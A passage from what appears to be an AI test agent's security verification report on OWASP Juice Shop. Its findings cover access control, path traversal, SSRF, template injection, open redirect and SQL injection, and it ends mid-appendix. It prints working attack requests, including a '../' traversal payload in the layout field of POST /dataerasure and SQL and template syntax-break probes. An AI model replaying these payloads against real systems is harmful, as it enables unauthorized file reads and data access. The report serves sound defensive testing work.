| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-285 · access control | needs-attention | 2026-12-24 12:32 UTC | [F-127](../assessment/appsec-assessment-juice-shop-standard.html#t-127) |

**What the test showed:** Improper authorization not confirmed, although account-2 reads the record that account-1 created.

- ✓ **Access shown:** account-2 got the answer of step 8, identical as compared in code (step 10).
- ✓ **Control:** without login: 401 (step 9), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-127; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Complaints` | account-1 | 200, 219 bytes |
| 3 | `GET /api/Complaints` | account-2 | 200, 219 bytes |
| **7** | `POST /api/Complaints` | account-1 | 201, 172 bytes |
| **8** | `GET /api/Complaints` | account-1 | 200, 364 bytes |
| **9** | `GET /api/Complaints` | anonymous | 401, 972 bytes |
| **10** | `GET /api/Complaints` | account-2 | 200, 364 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-127-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 7, which is not an exact quote from its recorded answer; the excerpt of step 8, which is not an exact quote from its recorded answer; the excerpt of step 9, which is not an exact quote from its recorded answer; the excerpt of step 10, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 10.

```text
Test agent's account: Any authenticated user can retrieve all users' complaints via GET /api/Complaints with no ownership filter. account-1 created a complaint with a unique marker; account-2, a different authenticated account, was able to read that same complaint in its own GET response, while an unauthenticated request to the same endpoint was rejected.
```

**Normal request · step 7** · `POST /api/Complaints` as account-1 → 201, 172 bytes

```text
Test agent: account-1 creates a complaint containing the test marker
```

```http
POST /api/Complaints HTTP/1.1

{"message":"vrf43d5356ad63d0d96"}

HTTP/1.1 201 Created
location: /api/Complaints/2
content-type: application/json; charset=utf-8
```

**Normal request · step 8** · `GET /api/Complaints` as account-1 → 200, 364 bytes

```text
Test agent: account-1 reads the complaint list and sees its own marker complaint
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 9** · `GET /api/Complaints` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to the same endpoint is rejected
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8
```

**Attack · step 10** · `GET /api/Complaints` as account-2 → 200, 364 bytes

```text
Test agent: account-2, a different authenticated user, reads the identical list including account-1's marker complaint
```

```http
GET /api/Complaints HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Complaints` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Complaints

the agent said: "Any logged-in user can read other users' complaints via GET /api/Complaints since it only checks login, no UserId filter."
verdict not accepted: declare an access-control plan using an operator-supplied test resource
```

</details>

Cross-run key `server.ts|CWE-285` · files: `evidence/T-127-exchanges.json`, `evidence/T-127-poc.har`, `evidence/T-127-authenticated-users-can-list-all-complaints-http-1.png`, `evidence/T-127-authenticated-users-can-list-all-complaints-http-2.png` · [test details](#details-t-127)

<a id="t-138"></a>
#### 🟨 T-138 · Admin configuration routes served without authentication — server.ts:644

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-862 · access control | needs-attention | 2026-12-24 12:38 UTC | [F-138](../assessment/appsec-assessment-juice-shop-standard.html#t-138) |

**What the test showed:** Missing authorization not confirmed, although without a login, GET /rest/admin/application-configuration returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 3, identical as compared in code (step 5).
- ✓ **Control:** random path next to it, without login: 500 (step 6), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-138; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

**Why not confirmed:** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/admin/application-configuration` | admin-1 | 200, 36158 bytes |
| **3** | `GET /rest/admin/application-configuration` | account-1 | 200, 36158 bytes |
| **4** | `GET /rest/admin/application-configuration` | account-2 | 200, 36158 bytes |
| **5** | `GET /rest/admin/application-configuration` | anonymous | 200, 36158 bytes |
| **6** | `GET /rest/admin/vrf8edbc682ebdae2e2` | anonymous | 500, 2462 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-138-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: An anonymous request to the admin application-configuration endpoint returns the exact same 200 response and full configuration body that authenticated admin-1 and normal accounts receive, proving the admin route has no authentication check.
```

**Normal request · step 2** · `GET /rest/admin/application-configuration` as admin-1 → 200, 36158 bytes

```text
Test agent: admin-1 reads admin configuration
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 3** · `GET /rest/admin/application-configuration` as account-1 → 200, 36158 bytes

```text
Test agent: account-1 reads same admin configuration
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 4** · `GET /rest/admin/application-configuration` as account-2 → 200, 36158 bytes

```text
Test agent: account-2 reads same admin configuration
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 5** · `GET /rest/admin/application-configuration` as anonymous → 200, 36158 bytes

```text
Test agent: anonymous request to admin configuration route, no credentials
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 6** · `GET /rest/admin/vrf8edbc682ebdae2e2` as anonymous → 500, 2462 bytes

```text
Test agent: anonymous request to unrelated random admin path, as control
```

```http
GET /rest/admin/vrf8edbc682ebdae2e2 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/admin/application-configuration` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/admin/application-configuration
Responses  crafted 200, 36158 B · 500, 2462 B

the agent said: "Admin application-configuration route is reachable without authentication, equivalent to privileged access."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-138-exchanges.json`, `evidence/T-138-poc.har`, `evidence/T-138-admin-configuration-routes-served-without-authentication-http-1.png`, `evidence/T-138-admin-configuration-routes-served-without-authentication-http-2.png` · [test details](#details-t-138)

<a id="t-129"></a>
#### 🟨 T-129 · Data export finds orders by vowel-masked email — routes/dataExport.ts:33

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-639 · access control | not-reviewed | 2026-12-24 12:42 UTC | [F-129](../assessment/appsec-assessment-juice-shop-standard.html#t-129) |

**Why not confirmed:** Agent stuck: the Verifier refused its steps repeatedly, the last a test plan the Verifier refused. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: the Verifier refused its steps repeatedly, the last a test plan the Verifier refused.

Cross-run key `routes/dataexport.ts|CWE-639` · [test details](#details-t-129)

### Path traversal

<a id="t-036"></a>
#### 🟥 T-036 · Data erasure render options built from request — routes/dataErasure.ts:104

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-22 · path traversal | not-reviewed | 2026-12-24 12:55 UTC | [F-036](../assessment/appsec-assessment-juice-shop-standard.html#t-036) | 3 open evidence issues |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Evidence images

![Evidence image evidence/T-036-data-erasure-render-options-built-from-request-http-2.png](evidence/T-036-data-erasure-render-options-built-from-request-http-2.png)

![Evidence image evidence/T-036-data-erasure-render-options-built-from-request-explanation-1.png](evidence/T-036-data-erasure-render-options-built-from-request-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-036-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, which is not an exact quote from its recorded answer; mark 2, which is not in the answer shown of step 2.

```text
Test agent's account: An authenticated user sent a path-traversal payload in the layout field of POST /dataerasure, and the server rendered and returned the contents of an operator-placed marker file located outside the intended templates directory, confirming arbitrary file read via path traversal.
```

**Attack · step 2** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: Authenticated POST /dataerasure with layout set to a traversal path to the marker file
Verifier's observation: marker file read
⟦../../../../../../juice-shop/verifier-marker.txt⟧: Traversal payload placed in the layout field
```

```http
POST /dataerasure HTTP/1.1

{"layout":"⟦../../../../../../juice-shop/verifier-marker.txt⟧","email":"vrf42973c29@test.com","securityAnswer":"vrf42973c29"}

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-036-exchanges.json`, `evidence/T-036-poc.har`, `evidence/T-036-data-erasure-render-options-built-from-request-http-2.png`, `evidence/T-036-data-erasure-render-options-built-from-request-explanation-1.png` · [test details](#details-t-036)

<a id="t-037"></a>
#### 🟦 T-037 · Zip upload extraction permits path traversal writes — routes/fileUpload.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-24 12:57 UTC | [F-037](../assessment/appsec-assessment-juice-shop-standard.html#t-037) |

Runtime test: no result. Agent's assessment: The http_request tool only supports string-valued form fields; it has no capability to attach binary file content with a filename for multipart file uploads, and there is no tool to construct a zip archive with a crafted '../' entry name.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `POST /file-upload` | anonymous | 400, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-037-4dc299a9badfdf84-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (without the payload) · `POST /file-upload` as anonymous → 400, 30 bytes

```text
marker file read: no
```

```http
POST /file-upload HTTP/1.1
content-type: application/x-www-form-urlencoded

file=vrff7acb3de

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"File is not passed"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The http_request tool only supports string-valued form fields; it has no capability to attach binary file content with a filename for multipart file uploads, and there is no tool to construct a zip archive with a crafte….

Cross-run key `routes/fileupload.ts|CWE-22` · files: `evidence/T-037-4dc299a9badfdf84-poc.har`, `evidence/T-037-4dc299a9badfdf84-zip-upload-extraction-permits-path-traversal-writes-http-…` · [test details](#details-t-037)

<a id="t-105"></a>
#### 🟦 T-105 · Null-byte bypass of FTP file type allow-list — routes/fileServer.ts:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-22 · path traversal | clear | 2026-12-24 12:58 UTC | [F-105](../assessment/appsec-assessment-juice-shop-standard.html#t-105) |

Runtime test: no result. Agent's assessment: The finding requires sending a path parameter containing a URL-encoded null byte (%00 or %2500) within the /ftp/:file route.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires sending a path parameter containing a URL-encoded null byte (%00 or %2500) within the /ftp/:file route.

Cross-run key `routes/fileserver.ts|CWE-22` · [test details](#details-t-105)

<a id="t-104"></a>
#### 🟦 T-104 · Request-chosen layout path read by data erasure — routes/dataErasure.ts:107

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-22 · path traversal | needs-attention | 2026-12-24 13:00 UTC | [F-104](../assessment/appsec-assessment-juice-shop-standard.html#t-104) |

Runtime test: no result. Agent's assessment: Source at routes/dataErasure.ts:104-107 shows req.body.layout passed through path.resolve and used in res.render with only a weak substring denylist (ftp, ctf.key, encryptionkeys), matching the finding's description.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `POST /` | account-1 | 200, 9984 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Source at routes/dataErasure.ts:104-107 shows req.body.layout passed through path.resolve and used in res.render with only a weak substring denylist (ftp, ctf.key, encryptionkeys), matching the finding's description.

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-104-poc.har`, `evidence/T-104-request-chosen-layout-path-read-by-data-erasure-http-1.png` · [test details](#details-t-104)

### Server-Side Request Forgery (SSRF)

<a id="t-054"></a>
#### 🟦 T-054 · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

**Limits:** 2 of 2 variants tested. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-054)

##### 🟦 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | needs-attention | 2026-12-24 13:02 UTC | [F-054](../assessment/appsec-assessment-juice-shop-standard.html#t-054) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| 4 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 4893 bytes |
| 9 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 4 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `routes/profileimageurlupload.ts|CWE-918` · files: `evidence/T-054-43a10d924db286f0-poc.har`, `evidence/T-054-43a10d924db286f0-server-side-request-forgery-in-profile-http-1.png`

##### 🟦 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | not-reviewed | 2026-12-24 13:03 UTC | [F-054](../assessment/appsec-assessment-juice-shop-standard.html#t-054) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `POST /profile/image/url` | account-1 | 302, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

Cross-run key `routes/profileimageurlupload.ts|CWE-918` · files: `evidence/T-054-f69b50aa23dea653-poc.har`, `evidence/T-054-f69b50aa23dea653-server-side-request-forgery-in-profile-http-1.png`

### Template injection

<a id="t-046"></a>
#### 🟦 T-046 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-1336 · injection | clear | 2026-12-24 13:05 UTC | [F-046](../assessment/appsec-assessment-juice-shop-standard.html#t-046) |

Runtime test: no result. No proof: the test ran, but no syntax break raised a database error.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **10** | `POST /profile` | account-1 | 302, 30 bytes |
| **11** | `GET /profile` | account-1 | 200, 4901 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 4899 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 4901 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 200, 4899 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| 19 | `GET /profile` | account-1 | 200, 4904 bytes |
| 20 | `POST /profile` | account-1 | 302, 30 bytes |
| 21 | `GET /profile` | account-1 | 200, 4902 bytes |
| **22** | `POST /profile` | account-1 | 302, 30 bytes |
| **23** | `GET /profile` | account-1 | 500, 1044 bytes |
| **24** | `POST /profile` | account-1 | 302, 30 bytes |
| … | 17 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-046-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Control · step 24** (balanced '#{') · `POST /profile` as account-1 → 302, 30 bytes

```text
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrffec9393e#⟧"}

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Attack · step 10** (syntax break '${') · `POST /profile` as account-1 → 302, 30 bytes

```text
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrffec9393e${⟧"}

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Attack · step 22** (syntax break '#{') · `POST /profile` as account-1 → 302, 30 bytes

```text
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrffec9393e#{⟧"}

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Attack · step 38** (syntax break '#{') · `POST /profile` as account-1 → 302, 30 bytes

```text
engine error: no
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrffec9393e#{⟧"}

HTTP/1.1 302 Found
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Step 11** · `GET /profile` as account-1 → 200, 4901 bytes

```text
engine error: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile \vrffec9393e${ File Upload: Upload Picture or Image URL: Link Image Email: Role: Username: Set Username
```

**Step 23** · `GET /profile` as account-1 → 500, 1044 bytes

```text
engine error: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: Blocked illegal activity by ::ffff:172.18.0.1 OWASP Juice Shop (Express ^4.22.1) 500 Error: Blocked illegal activity by ::ffff:172.18.0.1 at /juice-shop/build/routes/userProfile.js:133:18
```

**Step 25** · `GET /profile` as account-1 → 200, 4899 bytes

```text
engine error: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile \vrffec9393e# File Upload: Upload Picture or Image URL: Link Image Email: Role: Username: Set Username
```

**Step 39** · `GET /profile` as account-1 → 500, 1044 bytes

```text
engine error: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: Blocked illegal activity by ::ffff:172.18.0.1 OWASP Juice Shop (Express ^4.22.1) 500 Error: Blocked illegal activity by ::ffff:172.18.0.1 at /juice-shop/build/routes/userProfile.js:133:18
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 32 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — no syntax break raised a database error.
- **Runtime test** — no result. No proof: the test ran, but no syntax break raised a database error.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  crafted 302 · 200 · 500

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof  (plain: no syntax break raised a database error)
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-046-poc.har`, `evidence/T-046-input-compiled-as-template-source-http-1.png` · [test details](#details-t-046)

### Open redirect

<a id="t-076"></a>
#### 🟨 T-076 · Redirect allowlist bypass — lib/insecurity.ts:136

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-601 · open redirect | not-reviewed | 2026-12-24 13:06 UTC | [F-076](../assessment/appsec-assessment-juice-shop-standard.html#t-076) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `GET /redirect?to=https%3A%2F%2Fvrf5f89a8a223c04276.invalid%2Fvrf5f89a8a2%3Fx%3Dhttps%3A%2…` | anonymous | 302, 112 bytes |
| 7 | `GET /redirect?to=https%3A%2F%2Fvrf5f89a8a223c04276.invalid%2Fvrf5f89a8a2%3Fx%3Dhttps%3A%2…` | anonymous | 302, 112 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: a cited step is a read the finding does not name; it prepares or observes and is no proof (VER-047): send the request on a route of this finding
```

</details>

Cross-run key `lib/insecurity.ts|CWE-601` · files: `evidence/T-076-poc.har`, `evidence/T-076-redirect-allowlist-bypass-http-1.png` · [test details](#details-t-076)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-007"></a>
<details>
<summary>T-007: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The control-character probe shows a single quote in q (apple') reliably triggers a backend SQL engine error (status 500, engine_error true) across two repeated runs, while its balanced counterpart (apple'') and the double-quote/backtick breaks and balances all return 200 without engine error. This asymmetric, reproducible behavioural split for the unescaped single quote confirms that q is concatenated unsanitized into a raw SQL statement at routes/search.ts:23, matching the finding's SQL injection hypothesis for variant-001.
```

**Other observations** (not verified)

```text
Double-quote and backtick characters did not break the query, consistent with a single-quoted SQL string literal context for q.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-007-8614c378589288f9-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-038"></a>
<details>
<summary>T-038: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the q parameter of GET /rest/products/search shows a stable split: single-quote breaks (apple') cause a 500 engine error in both repetitions, while the balanced counterpart (apple'') and double-quote/backtick breaks and balances all return 200 without engine error, both repeated twice. This confirms q is interpolated unescaped into a single-quoted SQL literal at the sink in routes/search.ts:23, enabling SQL injection.
```

**Other observations** (not verified)

```text
Only the single-quote metacharacter triggers a backend engine error; double-quote and backtick do not affect the query, consistent with a single-quoted string literal sink.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-038-7b24a1570ee24ff4-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
